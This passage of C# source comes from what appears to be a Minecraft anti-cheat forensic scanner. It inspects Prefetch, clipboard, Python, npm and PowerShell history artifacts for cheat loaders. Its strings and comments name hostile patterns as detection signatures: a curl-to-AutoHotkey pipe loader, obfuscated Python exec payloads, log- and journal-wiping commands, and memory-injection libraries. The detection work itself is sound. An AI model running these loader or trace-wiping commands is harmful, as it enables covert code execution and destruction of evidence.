                HashSet<string> seenRefHit = new HashSet<string>(StringComparer.OrdinalIgnoreCase);

                foreach (string pf in files)
                {
                    string fn = Path.GetFileName(pf);
                    string fnUp = fn.ToUpperInvariant();
                    DateTime ts = File.GetLastWriteTime(pf);
                    SigDef sig = MatchDiskSignature(fn);
                    if (sig != null)
                    {
                        alerts.Add(MakeAlert("prefetch", sig.Severity, "[Prefetch] Выполнялся EXE: " + sig.Label,
                            "Запись Windows Prefetch подтверждает запуск исполняемого файла.", pf, ts));
                        AddTimeline(timeline, ts, "Prefetch", "Запуск (ЧИТ: " + sig.Label + ")", fn, "high");
                    }
                    else if ((DateTime.Now - ts).TotalHours <= 12)
                    {
                        AddTimeline(timeline, ts, "Prefetch", "Запуск EXE", fn, "info");
                    }

                    bool isJavaw = fnUp.StartsWith("JAVAW.EXE-");
                    bool isJava = isJavaw || fnUp.StartsWith("JAVA.EXE-");
                    bool isPython = fnUp.StartsWith("PYTHONW.EXE-") || fnUp.StartsWith("PYTHON.EXE-") || fnUp.StartsWith("PY.EXE-") || fnUp.StartsWith("PYW.EXE-");
                    bool isConsent = fnUp.StartsWith("CONSENT.EXE-");
                    bool isCurl = fnUp.StartsWith("CURL.EXE-");
                    bool isNode = fnUp.StartsWith("NODE.EXE-");
                    bool isAhk = fnUp.StartsWith("AUTOHOTKEY.EXE-") || fnUp.StartsWith("AUTOHOTKEYU64.EXE-") || fnUp.StartsWith("AUTOHOTKEYU32.EXE-") ||
                                 fnUp.StartsWith("AUTOHOTKEYA32.EXE-") || fnUp.StartsWith("AUTOHOTKEY64.EXE-") || fnUp.StartsWith("AUTOHOTKEY32.EXE-") ||
                                 fnUp.StartsWith("AUTOHOTKEYUX.EXE-");
                    bool isShell = fnUp.StartsWith("CMD.EXE-") || fnUp.StartsWith("POWERSHELL.EXE-");

                    if (isJava) hasJavawPf = true;

                    if (isJava || isPython || isConsent || isCurl || isAhk || isNode || isShell || sig != null)
                    {
                        List<DateTime> rTimes; int rCount; List<string> refs;
                        if (ParsePrefetchBinary(pf, out rTimes, out rCount, out refs))
                        {
                            if (isJavaw)
                            {
                                foreach (DateTime rt in rTimes)
                                    if ((DateTime.Now - rt).TotalHours <= 24) javawLaunchTimes.Add(rt);
                            }
                            if (isConsent)
                            {
                                foreach (DateTime rt in rTimes)
                                    if ((DateTime.Now - rt).TotalHours <= 48) consentTimes.Add(rt);
                            }
                            if (fnUp.StartsWith("PYTHONW.EXE-") || fnUp.StartsWith("PYW.EXE-"))
                            {
                                foreach (DateTime rt in rTimes)
                                    if ((DateTime.Now - rt).TotalHours <= 48) pywTimes.Add(rt);
                            }
                            if (isCurl)
                            {
                                foreach (DateTime rt in rTimes)
                                    if ((DateTime.Now - rt).TotalHours <= 72) curlTimes.Add(rt);
                            }
                            if (isAhk)
                            {
                                foreach (DateTime rt in rTimes)
                                    if ((DateTime.Now - rt).TotalHours <= 72) ahkTimes.Add(new KeyValuePair<string, DateTime>(fn, rt));
                            }

                            bool usedIdle = false;
                            bool usedInjectLib = false;
                            bool usedNetInPy = false;
                            bool usedNetInAhk = false;
                            foreach (string rf in refs)
                            {
                                string rfLow = rf.ToLowerInvariant();
                                if (isPython)
                                {
                                    if (rfLow.Contains("\\idlelib\\") || rfLow.Contains("pyshell") || rfLow.Contains("idle.pyw")) usedIdle = true;
                                    if (rfLow.Contains("pymem") || rfLow.Contains("readwritememory") || rfLow.Contains("frida") || rfLow.Contains("_ctypes.pyd")) usedInjectLib = true;
                                    if (rfLow.Contains("_ssl.pyd") || rfLow.Contains("_socket.pyd")) usedNetInPy = true;
                                }
                                if (isAhk)
                                {
                                    if (rfLow.EndsWith("\\winhttp.dll") || rfLow.EndsWith("\\wininet.dll") || rfLow.EndsWith("\\ws2_32.dll")) usedNetInAhk = true;
                                }
                                if (isNode)
                                {
                                    if ((rfLow.Contains("koffi.node") || rfLow.Contains("\\node_modules\\koffi\\") ||
                                         rfLow.Contains("\\ffi-napi\\") || rfLow.Contains("\\memoryjs\\")) &&
                                        seenRefHit.Add("node_ffi|" + fnUp))
                                    {
                                        DateTime latestNode = rTimes.Count > 0 ? rTimes[0] : ts;
                                        foreach (DateTime rt in rTimes) if (rt > latestNode) latestNode = rt;
                                        alerts.Add(MakeAlert("prefetch", "high",
                                            "[Prefetch] node.exe подгружал нативный FFI-инжектор (koffi.node)!",
                                            string.Format("{0}: запусков={1}, последний={2} — точная сигнатура Node.js + koffi лоадера (сохраняется даже после удаления koffi и закрытия консоли!).",
                                                fn, rCount, latestNode.ToString("yyyy-MM-dd HH:mm:ss")),
                                            rf, latestNode));
                                        AddTimeline(timeline, latestNode, "Prefetch", "Node.js + koffi FFI-инжектор", rf, "high");
                                    }
                                }
                                SigDef rSig = MatchDiskSignature(rf);
                                if (rSig != null && seenRefHit.Add(fnUp + "|" + rSig.Pattern))
                                {
                                    alerts.Add(MakeAlert("prefetch", "high",
                                        string.Format("[Prefetch] {0} подгружал чит-файл: {1}", fn.Split('-')[0], rSig.Label),
                                        "Обнаружено внутри декомпрессированного .pf файла (список загруженных модулей).", rf, ts));
                                }
                            }

                            if (isAhk && usedNetInAhk)
                            {
                                DateTime latestAhk = rTimes.Count > 0 ? rTimes[0] : ts;
                                foreach (DateTime rt in rTimes) if (rt > latestAhk) latestAhk = rt;
                                if (IsNearAnyMcStart(latestAhk, mcStarts, 45))
                                {
                                    alerts.Add(MakeAlert("prefetch", "high",
                                        string.Format("[Prefetch] {0} подгружал сетевые DLL (WinHTTP/WinInet/WS2_32) рядом с Minecraft!", fn.Split('-')[0]),
                                        string.Format("{0}: запусков={1}, последний={2} — обычные оффлайн-макросы AHK не работают с сетью; характерно для AHK-лоадера.",
                                            fn, rCount, latestAhk.ToString("HH:mm:ss")),
                                        pf, latestAhk));
                                    AddTimeline(timeline, latestAhk, "Prefetch", "Сетевой AutoHotkey рядом с MC", fn, "high");
                                }
                            }

                            if (isPython)
                            {
                                DateTime latestPy = rTimes.Count > 0 ? rTimes[0] : ts;
                                foreach (DateTime rt in rTimes) if (rt > latestPy) latestPy = rt;
                                bool nearMc = IsNearAnyMcStart(latestPy, mcStarts, 45);
                                bool isPyw = fnUp.StartsWith("PYTHONW.EXE-") || fnUp.StartsWith("PYW.EXE-");
                                if (usedIdle && (nearMc || (DateTime.Now - latestPy).TotalHours <= 24))
                                {
                                    bool crit = nearMc || usedNetInPy || usedInjectLib || (DateTime.Now - latestPy).TotalHours <= 3;
                                    alerts.Add(MakeAlert("prefetch", crit ? "high" : "medium",
                                        "[Prefetch] Запускался Python IDLE Shell (idlelib)!",
                                        string.Format("{0}: запусков={1}, последний={2}, ctypes={3}, сеть/SSL={4} — характерно для IDLE-лоадера SystemDLC.",
                                            fn, rCount, latestPy.ToString("HH:mm:ss"), usedInjectLib ? "да" : "нет", usedNetInPy ? "да" : "нет"),
                                        pf, latestPy));
                                    AddTimeline(timeline, latestPy, "Prefetch", "Запуск Python IDLE (idlelib)", fn, crit ? "high" : "medium");
                                }
                                else if ((isPyw || usedInjectLib) && nearMc)
                                {
                                    alerts.Add(MakeAlert("prefetch", "high",
                                        string.Format("[Prefetch] Запуск {0} рядом с сессией Minecraft!", fn.Split('-')[0]),
                                        string.Format("Последний запуск в {0} (всего {1}), ctypes={2}, сеть/SSL={3}.", latestPy.ToString("HH:mm:ss"), rCount, usedInjectLib ? "да" : "нет", usedNetInPy ? "да" : "нет"),
                                        pf, latestPy));
                                    AddTimeline(timeline, latestPy, "Prefetch", "Запуск Python рядом с MC", fn, "high");
                                }
                            }
                        }
                    }
                }

                // UAC Elevation Correlation: CONSENT.EXE (UAC prompt) immediately followed (0..25s) by PYTHONW.EXE (IDLE Run as Administrator!)
                foreach (DateTime pt in pywTimes)
                {
                    bool matchedUac = false;
                    foreach (DateTime ct in consentTimes)
                    {
                        double delta = (pt - ct).TotalSeconds;
                        if (delta >= -2 && delta <= 25)
                        {
                            alerts.Add(MakeAlert("prefetch", "high",
                                "[Prefetch / UAC] Python IDLE (pythonw.exe) запускался ОТ ИМЕНИ АДМИНИСТРАТОРА!",
                                string.Format("UAC (consent.exe в {0}) → pythonw.exe в {1} (Δ {2:F0}с) — точное совпадение с шагом запуска IDLE от имени Администратора (SystemDLC)!",
                                    ct.ToString("HH:mm:ss"), pt.ToString("HH:mm:ss"), Math.Abs(delta)),
                                Path.Combine(pfDir, "PYTHONW.EXE-*.pf"), pt));
                            AddTimeline(timeline, pt, "UAC→IDLE", "Запуск Python IDLE от Админа", "consent.exe → pythonw.exe", "high");
                            matchedUac = true;
                            break;
                        }
                    }
                    if (matchedUac) break;
                }

                // Fileless AHK Pipe Correlation: CURL.EXE and AUTOHOTKEY*.EXE launched within <= 20s (exact match for "curl -s http://... | AutoHotkeyU64.exe *"!)
                bool matchedCurlAhk = false;
                foreach (KeyValuePair<string, DateTime> ahk in ahkTimes)
                {
                    foreach (DateTime ct in curlTimes)
                    {
                        double delta = Math.Abs((ahk.Value - ct).TotalSeconds);
                        if (delta <= 20.0)
                        {
                            alerts.Add(MakeAlert("prefetch", "high",
                                "[Prefetch] Связка curl.exe | AutoHotkey (бесфайловый AHK-инжектор!)",
                                string.Format("CURL.EXE ({0}) и {1} ({2}) запущены с разницей {3:F0}с — точное совпадение с пайп-лоадером «curl http://... | AutoHotkeyU64.exe *»!",
                                    ct.ToString("yyyy-MM-dd HH:mm:ss"), ahk.Key.Split('-')[0], ahk.Value.ToString("yyyy-MM-dd HH:mm:ss"), delta),
                                Path.Combine(pfDir, ahk.Key), ahk.Value));
                            AddTimeline(timeline, ahk.Value, "Prefetch", "Связка curl | AutoHotkey (бесфайловый инжект)", ahk.Key, "high");
                            matchedCurlAhk = true;
                            break;
                        }
                    }
                    if (matchedCurlAhk) break;
                }

                // UAC Elevation Correlation for AutoHotkey: CONSENT.EXE -> AUTOHOTKEY*.EXE (0..30s)
                if (!matchedCurlAhk)
                {
                    bool matchedAhkUac = false;
                    foreach (KeyValuePair<string, DateTime> ahk in ahkTimes)
                    {
                        foreach (DateTime ct in consentTimes)
                        {
                            double delta = (ahk.Value - ct).TotalSeconds;
                            if (delta >= -2 && delta <= 30)
                            {
                                alerts.Add(MakeAlert("prefetch", "high",
                                    "[Prefetch / UAC] AutoHotkey запускался ОТ ИМЕНИ АДМИНИСТРАТОРА!",
                                    string.Format("UAC (consent.exe в {0}) → {1} в {2} (Δ {3:F0}с) — характерно для AHK-лоадеров (требуют права Админа для инжекта).",
                                        ct.ToString("HH:mm:ss"), ahk.Key.Split('-')[0], ahk.Value.ToString("HH:mm:ss"), Math.Abs(delta)),
                                    Path.Combine(pfDir, ahk.Key), ahk.Value));
                                AddTimeline(timeline, ahk.Value, "UAC→AHK", "Запуск AutoHotkey от Админа", ahk.Key, "high");
                                matchedAhkUac = true;
                                break;
                            }
                        }
                        if (matchedAhkUac) break;
                    }
                }

                // Dual-Minecraft Prefetch Check 1: JAVAW.EXE launched AFTER currently running Minecraft started!
                javawLaunchTimes.Sort();
                if (mcStarts != null && mcStarts.Count > 0)
                {
                    if (!hasJavawPf && isAdmin)
                    {
                        antiSsAlerts.Add(MakeAlert("prefetch", "high", "[Prefetch] Отсутствует JAVAW.EXE-*.pf при запущенном Minecraft!",
                            "Minecraft работает прямо сейчас, но его .pf файла нет в C:\\Windows\\Prefetch — вероятно удалён перед проверкой!", pfDir, DateTime.Now));
                    }
                    DateTime earliestRunning = mcStarts[0];
                    foreach (DateTime s in mcStarts) if (s < earliestRunning) earliestRunning = s;

                    foreach (DateTime jt in javawLaunchTimes)
                    {
                        // Check if this javaw launch is NOT one of the currently running start times (within +-20s) and happened AFTER earliestRunning!
                        bool matchesRunning = false;
                        foreach (DateTime rs in mcStarts)
                            if (Math.Abs((jt - rs).TotalSeconds) <= 25) { matchesRunning = true; break; }

                        if (!matchesRunning && jt > earliestRunning.AddSeconds(25))
                        {
                            antiSsAlerts.Add(MakeAlert("dualmc", "high",
                                "[Prefetch / Двойной майн] Запускался ВТОРОЙ javaw.exe после старта текущего Minecraft!",
                                string.Format("Текущий клиент запущен в {0}, но Prefetch зафиксировал ещё один запуск javaw.exe в {1} (уже закрыт!).",
                                    earliestRunning.ToString("HH:mm:ss"), jt.ToString("HH:mm:ss")),
                                Path.Combine(pfDir, "JAVAW.EXE-*.pf"), jt));
                            AddTimeline(timeline, jt, "Prefetch", "Запуск 2-го javaw.exe (закрыт)", "JAVAW.EXE", "high");
                            break;
                        }
                    }
                }

                // Dual-Minecraft Prefetch Check 2: Two distinct javaw.exe launches within 5 minutes of each other in the last 3 hours!
                for (int i = 0; i + 1 < javawLaunchTimes.Count; i++)
                {
                    DateTime t1 = javawLaunchTimes[i];
                    DateTime t2 = javawLaunchTimes[i + 1];
                    double gapSec = (t2 - t1).TotalSeconds;
                    if (gapSec >= 3 && gapSec <= 300 && (DateTime.Now - t2).TotalHours <= 3)
                    {
                        bool mcActive = mcStarts != null && mcStarts.Count > 0;
                        antiSsAlerts.Add(MakeAlert("dualmc", mcActive ? "high" : "medium",
                            string.Format("[Prefetch / Двойной майн] Двойной запуск javaw.exe за {0:F0} сек!", gapSec),
                            string.Format("Prefetch зафиксировал два запуска javaw.exe подряд: в {0} и в {1} (характерно для двойного майна / синхронизации).",
                                t1.ToString("HH:mm:ss"), t2.ToString("HH:mm:ss")),
                            Path.Combine(pfDir, "JAVAW.EXE-*.pf"), t2));
                        break;
                    }
                }
            }
            catch (UnauthorizedAccessException)
            {
                alerts.Add(MakeAlert("prefetch", "info", "Prefetch недоступен без прав Администратора",
                    "Перезапустите чекер от имени Администратора для проверки C:\\Windows\\Prefetch (включая двойные запуски javaw и Python IDLE).", pfDir, DateTime.Now));
            }
            catch { }
        }

        // Dedicated Python IDLE / Clipboard / REPL / PowerShell History / Fresh Python & Injection Libs Forensic Scanner (Zero-Admin!)
        private static void ScanPythonAndScriptInjectors(List<DateTime> mcStarts, List<string> gameDirs, List<ForensicAlert> alerts, List<ForensicAlert> antiSsAlerts, List<TimelineEvent> timeline)
        {
            string userProf = Environment.GetFolderPath(Environment.SpecialFolder.UserProfile);
            string localApp = Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData);
            string roamApp = Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData);

            // 1. Read-Only Clipboard Check (catches pasted obfuscated IDLE payload like getattr(__builtins__,('ex','ec')...))
            try
            {
                string clip = ReadClipboardTextReadOnly();
                if (!string.IsNullOrEmpty(clip) && !clip.StartsWith("enjoy —", StringComparison.OrdinalIgnoreCase))
                {
                    string obf = LiveMemoryScanner.DetectObfuscatedPythonLoader(clip);
                    if (obf != null)
                    {
                        alerts.Add(MakeAlert("clipboard", "high", "[Буфер обмена] Обнаружен обфусцированный Python-инжектор / лоадер!",
                            obf + " | Фрагмент: " + Truncate(clip.Replace("\r", " ").Replace("\n", " "), 120), "Windows Clipboard", DateTime.Now));
                        AddTimeline(timeline, DateTime.Now, "Clipboard", "Пейлоад Python-инжектора", "Clipboard", "high");
                    }
                    else
                    {
                        string clipLow = clip.ToLowerInvariant();
                        if ((clipLow.Contains("system loader") || clipLow.Contains("systemloader") || clipLow.Contains("systemdlc")) && !clipLow.Contains("enjoy.bat"))
                        {
                            alerts.Add(MakeAlert("clipboard", "high", "[Буфер обмена] Упоминание System Loader / SystemDLC в буфере обмена!",
                                Truncate(clip.Replace("\r", " ").Replace("\n", " "), 140), "Windows Clipboard", DateTime.Now));
                        }
                    }
                }
            }
            catch { }

            // 2. Python REPL history (%USERPROFILE%\.python_history)
            try
            {
                string pyHist = Path.Combine(userProf, ".python_history");
                if (File.Exists(pyHist))
                {
                    FileInfo fi = new FileInfo(pyHist);
                    string txt = ReadSharedText(pyHist);
                    string obf = LiveMemoryScanner.DetectObfuscatedPythonLoader(txt);
                    if (obf != null)
                    {
                        alerts.Add(MakeAlert("python", "high", "[.python_history] В истории Python найден обфусцированный инжектор!",
                            obf, pyHist, fi.LastWriteTime));
                        AddTimeline(timeline, fi.LastWriteTime, "Python", "Обфусцированный код в .python_history", pyHist, "high");
                    }
                    else if (IsNearAnyMcStart(fi.LastWriteTime, mcStarts, 45))
                    {
                        alerts.Add(MakeAlert("python", "medium", "[.python_history] История Python обновлялась рядом со стартом Minecraft",
                            "Файл .python_history изменён в " + fi.LastWriteTime.ToString("HH:mm:ss"), pyHist, fi.LastWriteTime));
                    }
                }
            }
            catch { }

            // 3. Python IDLE config & recent files (%USERPROFILE%\.idlerc)
            try
            {
                string idleDir = Path.Combine(userProf, ".idlerc");
                if (Directory.Exists(idleDir))
                {
                    DateTime latestIdle = Directory.GetLastWriteTime(idleDir);
                    foreach (string f in Directory.GetFiles(idleDir))
                    {
                        DateTime ft = File.GetLastWriteTime(f);
                        if (ft > latestIdle) latestIdle = ft;
                    }
                    if ((DateTime.Now - latestIdle).TotalHours <= 24)
                    {
                        bool near = IsNearAnyMcStart(latestIdle, mcStarts, 60) || (DateTime.Now - latestIdle).TotalHours <= 3;
                        alerts.Add(MakeAlert("python", near ? "high" : "medium", "[Python IDLE] Обнаружена недавняя активность IDLE Shell (.idlerc)!",
                            "Папка настроек IDLE обновлялась " + latestIdle.ToString("yyyy-MM-dd HH:mm:ss") + " — IDLE Shell часто используется для скрытого инжекта.",
                            idleDir, latestIdle));
                        AddTimeline(timeline, latestIdle, "IDLE", "Активность Python IDLE (.idlerc)", idleDir, near ? "high" : "medium");
                    }
                    string recFile = Path.Combine(idleDir, "recent-files.lst");
                    if (File.Exists(recFile))
                    {
                        foreach (string line in File.ReadAllLines(recFile, Encoding.UTF8))
                        {
                            string sp = line.Trim();
                            if (string.IsNullOrEmpty(sp)) continue;
                            if (!File.Exists(sp))
                            {
                                alerts.Add(MakeAlert("python", "high", "[Python IDLE] Открытый в IDLE скрипт был удалён!",
                                    "IDLE запомнил путь к .py/.pyw файлу в recent-files.lst, но файл уже удалён с диска.", sp, File.GetLastWriteTime(recFile)));
                            }
                            else
                            {
                                try
                                {
                                    if (new FileInfo(sp).Length < 1024 * 1024)
                                    {
                                        string obf = LiveMemoryScanner.DetectObfuscatedPythonLoader(ReadSharedText(sp));
                                        if (obf != null)
                                            alerts.Add(MakeAlert("python", "high", "[Python IDLE] Обфусцированный инжектор в недавнем файле IDLE!", obf, sp, File.GetLastWriteTime(sp)));
                                    }
                                }
                                catch { }
                            }
                        }
                    }
                }
            }
            catch { }

            // 4. Python Installations: idlelib\__pycache__\pyshell*.pyc (exact IDLE launch timestamp WITHOUT Admin!) + Fresh Python install + Memory Injection site-packages
            List<string> pyRoots = new List<string>();
            try
            {
                string lp = Path.Combine(localApp, "Programs\\Python");
                if (Directory.Exists(lp)) pyRoots.AddRange(Directory.GetDirectories(lp, "Python*"));
                foreach (string d in Directory.GetDirectories("C:\\", "Python*")) pyRoots.Add(d);
                string pf = Environment.GetFolderPath(Environment.SpecialFolder.ProgramFiles);
                if (Directory.Exists(pf)) pyRoots.AddRange(Directory.GetDirectories(pf, "Python*"));
            }
            catch { }

            HashSet<string> seenPyRoot = new HashSet<string>(StringComparer.OrdinalIgnoreCase);
            bool hasMc = (mcStarts != null && mcStarts.Count > 0) || (gameDirs != null && gameDirs.Count > 0);
            foreach (string pyDir in pyRoots)
            {
                if (!Directory.Exists(pyDir) || !seenPyRoot.Add(Path.GetFullPath(pyDir))) continue;
                try
                {
                    string verName = Path.GetFileName(pyDir);
                    DateTime instTime = Directory.GetCreationTime(pyDir);
                    if (hasMc && (DateTime.Now - instTime).TotalHours <= 48)
                    {
                        alerts.Add(MakeAlert("python", "medium", string.Format("[Python] Свежая установка {0} (менее 48ч назад)", verName),
                            "Python установлен " + instTime.ToString("yyyy-MM-dd HH:mm") + " — игроки часто ставят Python (в т.ч. 3.14/3.15) специально ради запуска IDLE-инжектора.",
                            pyDir, instTime));
                        AddTimeline(timeline, instTime, "Python", "Установка " + verName, pyDir, "medium");
                    }

                    // Check idlelib\__pycache__\pyshell*.pyc — proves IDLE Shell was launched even if BAM & Prefetch were wiped!
                    string idleCache = Path.Combine(pyDir, "Lib\\idlelib\\__pycache__");
                    if (Directory.Exists(idleCache))
                    {
                        DateTime pyshellTs = DateTime.MinValue;
                        string pyshellFile = "";
                        foreach (string pyc in Directory.GetFiles(idleCache, "pyshell*.pyc"))
                        {
                            DateTime ft = File.GetLastWriteTime(pyc);
                            if (ft > pyshellTs) { pyshellTs = ft; pyshellFile = pyc; }
                        }
                        if (pyshellTs > DateTime.MinValue && (DateTime.Now - pyshellTs).TotalHours <= 48)
                        {
                            bool crit = IsNearAnyMcStart(pyshellTs, mcStarts, 60) || (DateTime.Now - pyshellTs).TotalHours <= 3;
                            alerts.Add(MakeAlert("python", crit ? "high" : "medium",
                                string.Format("[Python IDLE] Запускался IDLE Shell ({0})!", verName),
                                "Компиляция idlelib\\__pycache__\\pyshell*.pyc подтверждает запуск IDLE Shell в " + pyshellTs.ToString("yyyy-MM-dd HH:mm:ss") + " (работает даже без прав Админа и после очистки Prefetch!).",
                                pyshellFile, pyshellTs));
                            AddTimeline(timeline, pyshellTs, "IDLE", "Запуск IDLE (" + verName + ")", pyshellFile, crit ? "high" : "medium");
                        }
                    }

                    // Check site-packages for dedicated memory-injection / macro-automation packages
                    string spDir = Path.Combine(pyDir, "Lib\\site-packages");
                    if (Directory.Exists(spDir))
                    {
                        string[] highLibs = new string[] { "pymem", "readwritememory", "frida" };
                        string[] medLibs = new string[] { "pydirectinput", "pynput", "keyboard", "mouse" };
                        foreach (string lib in highLibs)
                        {
                            string p = Path.Combine(spDir, lib);
                            if (Directory.Exists(p))
                                alerts.Add(MakeAlert("python", "high", "[Python] Установлена библиотека инжекта/чтения памяти: " + lib,
                                    "Библиотека для прямого чтения/записи RAM процессов Windows.", p, Directory.GetCreationTime(p)));
                        }
                        foreach (string lib in medLibs)
                        {
                            string p = Path.Combine(spDir, lib);
                            if (Directory.Exists(p))
                                alerts.Add(MakeAlert("python", "medium", "[Python] Установлена библиотека автокликера/макросов: " + lib,
                                    "Используется в Python-автокликерах, триггерботах и макросах.", p, Directory.GetCreationTime(p)));
                        }
                    }
                }
                catch { }
            }

            // 4b. Node.js Global FFI Loader Artifacts: global koffi / ffi-napi / memoryjs + HKCU\Environment\NODE_PATH (from "npm install -g koffi" + "setx NODE_PATH")!
            try
            {
                string nodePathEnv = "";
                try
                {
                    using (RegistryKey envKey = Registry.CurrentUser.OpenSubKey("Environment"))
                    {
                        if (envKey != null)
                        {
                            object v = envKey.GetValue("NODE_PATH");
                            if (v != null) nodePathEnv = v.ToString().Trim();
                        }
                    }
                }
                catch { }

                List<string> npmGlobalRoots = new List<string>();
                npmGlobalRoots.Add(Path.Combine(roamApp, "npm\\node_modules"));
                npmGlobalRoots.Add(Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.ProgramFiles), "nodejs\\node_modules"));
                npmGlobalRoots.Add(Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.UserProfile), ".npm-global\\node_modules"));
                if (!string.IsNullOrEmpty(nodePathEnv))
                {
                    foreach (string part in nodePathEnv.Split(new char[] { ';' }, StringSplitOptions.RemoveEmptyEntries))
                    {
                        string pt = part.Trim().Trim('"');
                        if (!string.IsNullOrEmpty(pt)) npmGlobalRoots.Add(pt);
                    }
                }

                HashSet<string> seenNpmDir = new HashSet<string>(StringComparer.OrdinalIgnoreCase);
                string[] nodeInjectPkgs = new string[] { "koffi", "ffi-napi", "memoryjs" };
                bool foundGlobalNodeFfi = false;
                foreach (string nmDir in npmGlobalRoots)
                {
                    if (!Directory.Exists(nmDir) || !seenNpmDir.Add(Path.GetFullPath(nmDir))) continue;
                    foreach (string pkg in nodeInjectPkgs)
                    {
                        string pkgPath = Path.Combine(nmDir, pkg);
                        if (Directory.Exists(pkgPath))
                        {
                            foundGlobalNodeFfi = true;
                            DateTime ct = Directory.GetCreationTime(pkgPath);
                            alerts.Add(MakeAlert("node", "high",
                                string.Format("[Node.js] Установлена глобальная FFI-библиотека инжекта: {0}!", pkg),
                                string.Format("Глобальный пакет {0} (npm install -g {0}) используется Node.js-лоадерами для вызова VirtualAlloc/RtlMoveMemory/CreateThread через kernel32.dll.", pkg),
                                pkgPath, ct));
                            AddTimeline(timeline, ct, "Node.js", "Установка npm -g " + pkg, pkgPath, "high");
                        }
                    }
                }

                if (!string.IsNullOrEmpty(nodePathEnv) && nodePathEnv.ToLowerInvariant().Contains("npm\\node_modules"))
                {
                    alerts.Add(MakeAlert("node", foundGlobalNodeFfi ? "high" : "medium",
                        "[Node.js / Реестр] Задана глобальная переменная NODE_PATH на npm\\node_modules!",
                        foundGlobalNodeFfi
                            ? ("HKCU\\Environment\\NODE_PATH = " + nodePathEnv + " + установлен глобальный koffi/FFI — точное совпадение с инструкцией Node.js-лоадера (setx NODE_PATH)!")
                            : ("HKCU\\Environment\\NODE_PATH = " + nodePathEnv + " — характерный след команды «for /f ... ('npm root -g') do setx NODE_PATH» (остаётся в реестре даже после удаления koffi!)."),
                        "HKCU\\Environment\\NODE_PATH -> " + nodePathEnv, DateTime.MinValue));
                }

                // Check npm-cache index for koffi (survives "npm uninstall -g koffi"!)
                if (!foundGlobalNodeFfi)
                {
                    string[] cacheDirs = new string[]
                    {
                        Path.Combine(localApp, "npm-cache\\_cacache\\index-v5"),
                        Path.Combine(roamApp, "npm-cache\\_cacache\\index-v5")
                    };
                    foreach (string cDir in cacheDirs)
                    {
                        if (!Directory.Exists(cDir)) continue;
                        int scannedIdx = 0;
                        bool foundInCache = false;
                        foreach (string f in Directory.EnumerateFiles(cDir, "*", SearchOption.AllDirectories))
                        {
                            if (++scannedIdx > 1500) break;
                            try
                            {
                                FileInfo fi = new FileInfo(f);
                                if (fi.Length == 0 || fi.Length > 65536) continue;
                                string txt = ReadSharedText(f);
                                if (txt.IndexOf("/koffi/-/", StringComparison.OrdinalIgnoreCase) >= 0 ||
                                    txt.IndexOf("/koffi\"", StringComparison.OrdinalIgnoreCase) >= 0 ||
                                    txt.IndexOf("registry.npmjs.org/koffi", StringComparison.OrdinalIgnoreCase) >= 0)
                                {
                                    alerts.Add(MakeAlert("node", "high",
                                        "[npm-cache] След удалённого пакета koffi (Node.js FFI-лоадер)!",
                                        "В кэше npm сохранилась запись загрузки registry.npmjs.org/koffi — пакет устанавливался и позже был удалён.",
                                        f, fi.LastWriteTime));
                                    AddTimeline(timeline, fi.LastWriteTime, "npm-cache", "Загрузка koffi (удалён)", f, "high");
                                    foundInCache = true;
                                    break;
                                }
                            }
                            catch { }
                        }
                        if (foundInCache) break;
                    }
                }
            }
            catch { }

            // 5. PowerShell ConsoleHost_history.txt (catches iex/irm/RunAs/Anti-SS cleanup commands!)
            try
            {
                string psHist = Path.Combine(roamApp, "Microsoft\\Windows\\PowerShell\\PSReadLine\\ConsoleHost_history.txt");
                if (File.Exists(psHist))
                {
                    string[] lines = File.ReadAllLines(psHist, Encoding.UTF8);
                    int start = Math.Max(0, lines.Length - 250);
                    HashSet<string> seenCmd = new HashSet<string>(StringComparer.OrdinalIgnoreCase);
                    for (int i = start; i < lines.Length; i++)
                    {
                        string ln = lines[i].Trim();
                        if (ln.Length < 6) continue;
                        string low = ln.ToLowerInvariant();
                        if (low.Contains("enjoy.bat") || low.Contains("mc_checker") || low.Contains("antigravity")) continue;

                        if ((low.Contains("fsutil") && low.Contains("deletejournal")) ||
                            low.Contains("wevtutil cl") || low.Contains("clear-eventlog") ||
                            (low.Contains("prefetch") && (low.Contains("remove-item") || low.Contains("del ") || low.Contains("rm "))))
                        {
                            if (seenCmd.Add("antiss|" + low))
                            {
                                ForensicAlert ha = MakeAlert("pshistory", "high", "[PowerShell History] Команда очистки следов Windows!", Truncate(ln, 160), psHist, File.GetLastWriteTime(psHist));
                                int cFrom = Math.Max(0, i - 12), cTo = Math.Min(lines.Length - 1, i + 12);
                                for (int ci = cFrom; ci <= cTo; ci++) ha.ContextLines.Add(string.Format("{0} {1,5} │ {2}", ci == i ? ">>" : "  ", ci + 1, lines[ci]));
                                antiSsAlerts.Add(ha);
                            }
                        }
                        else
                        {
                            string pipeSnip;
                            string pipeHit = LiveMemoryScanner.DetectFilelessPipeLoader(ln, out pipeSnip);
                            string nodeSnip = "", nodeDec = "";
                            string nodeHit = (pipeHit == null) ? LiveMemoryScanner.DetectNodeKoffiLoader(ln, out nodeSnip, out nodeDec) : null;
                            if (pipeHit != null)
                            {
                                if (seenCmd.Add("pipe|" + low))
                                {
                                    ForensicAlert ha = MakeAlert("pshistory", "high", "[PowerShell History] Бесфайловый AHK/сетевой лоадер через пайп!", Truncate(ln, 180), psHist, File.GetLastWriteTime(psHist));
                                    int cFrom = Math.Max(0, i - 12), cTo = Math.Min(lines.Length - 1, i + 12);
                                    for (int ci = cFrom; ci <= cTo; ci++) ha.ContextLines.Add(string.Format("{0} {1,5} │ {2}", ci == i ? ">>" : "  ", ci + 1, lines[ci]));
                                    alerts.Add(ha);
                                }
                            }
                            else if (nodeHit != null)
                            {
                                if (seenCmd.Add("node|" + low))
                                {
                                    ForensicAlert ha = MakeAlert("pshistory", "high", "[PowerShell History] Node.js / koffi лоадер!", Truncate(ln, 180), psHist, File.GetLastWriteTime(psHist));
                                    int cFrom = Math.Max(0, i - 12), cTo = Math.Min(lines.Length - 1, i + 12);
                                    for (int ci = cFrom; ci <= cTo; ci++) ha.ContextLines.Add(string.Format("{0} {1,5} │ {2}", ci == i ? ">>" : "  ", ci + 1, lines[ci]));
                                    if (!string.IsNullOrEmpty(nodeDec))
                                    {
                                        ha.ContextLines.Add("");
                                        ha.ContextLines.Add("── декодированный JS-пейлоад ──");
                                        foreach (string dl in nodeDec.Split(new char[] { '\r', '\n' }, StringSplitOptions.RemoveEmptyEntries))
                                            ha.ContextLines.Add("   " + dl);
